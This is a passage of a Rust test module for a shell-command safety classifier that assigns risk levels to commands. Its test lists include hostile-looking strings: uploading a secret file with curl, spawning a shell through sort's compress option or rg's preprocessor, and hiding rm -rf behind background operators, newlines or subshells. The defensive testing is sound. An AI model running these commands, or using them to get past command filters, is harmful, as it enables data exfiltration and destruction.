            assert_eq!(c.classify(cmd), RiskLevel::R2, "expected R2 for: {cmd}");
        }

        // 3. File-writing / uploading / exec flags on sort, uniq, xxd, curl, find, rg, xargs.
        assert_eq!(c.classify("curl -s https://example.com/health"), RiskLevel::R0);
        assert_eq!(c.classify("find . -maxdepth 2 -name '*.py'"), RiskLevel::R0);
        assert_eq!(c.classify("uniq -c access.log"), RiskLevel::R0);
        assert_eq!(c.classify("xargs -0 grep -n needle"), RiskLevel::R0);
        for cmd in [
            "sort -o overwritten.txt input.txt",
            "sort -uo overwritten.txt input.txt",
            "sort --output=overwritten.txt input.txt",
            "sort --compress-program=sh input.txt",
            "uniq input.txt overwritten.txt",
            "xxd input.bin overwritten.hex",
            "curl -o payload.bin https://example.com/a",
            "curl -O https://example.com/a",
            "curl -T secret.txt https://example.com/upload",
            "curl -D headers.txt https://example.com",
            "curl -c cookies.txt https://example.com",
            "find . -name '*.py' -fprint leaked.txt",
            "find . -fprint0 leaked.txt",
            "find . -fprintf leaked.txt '%p\\n'",
            "find . -fls leaked.txt",
            "find . -ok rm {} \\;",
            "rg --pre sh needle",
            "xargs -I grep rm -f grep",
        ] {
            assert_eq!(c.classify(cmd), RiskLevel::R2, "expected R2 for: {cmd}");
        }

        // 4. ip, hostname, date strict read-only whitelists.
        for ok_cmd in [
            "ip addr",
            "ip -br link show",
            "ip -4 route list",
            "hostname",
            "hostname -f",
            "hostname -I",
            "date",
            "date -u '+%Y-%m-%dT%H:%M:%SZ'",
        ] {
            assert_eq!(c.classify(ok_cmd), RiskLevel::R0, "expected R0 for: {ok_cmd}");
        }
        for bad_cmd in [
            "ip link set eth0 down",
            "ip route del default",
            "ip addr add 10.0.0.2/24 dev eth0",
            "ip -b /tmp/batch",
            "hostname new-host",
            "hostname -F /tmp/host",
            "date -s '2026-01-01 00:00:00'",
            "date --set='2026-01-01'",
            "date 12201300",
        ] {
            assert_eq!(c.classify(bad_cmd), RiskLevel::R2, "expected R2 for: {bad_cmd}");
        }

        // 5. Shell background `&`, newline chaining, and subshells never bypass R2/R3.
        assert_eq!(c.classify("ls & touch /tmp/bg"), RiskLevel::R2);
        assert_eq!(c.classify("ls & rm -rf /tmp/x"), RiskLevel::R3);
        assert_eq!(c.classify("ls\nrm -rf /tmp/x"), RiskLevel::R3);
        assert_eq!(c.classify("(rm -rf /tmp/x)"), RiskLevel::R3);
        assert_eq!(c.classify("(ls)"), RiskLevel::R2);
        assert_eq!(c.classify("ls 2>&1"), RiskLevel::R0);
    }

    #[test]
    fn custom_rules_and_device_min_risk() {
        let c = SafetyClassifier::new()
            .with_rules(vec![CustomRule {
                pattern: "my-readonly-probe".into(),
                is_regex: false,
                risk: RiskLevel::R0,
            }])
            .with_device_min_risk(Some(RiskLevel::R2));

        assert_eq!(c.classify("my-readonly-probe --fast"), RiskLevel::R2);
    }
}
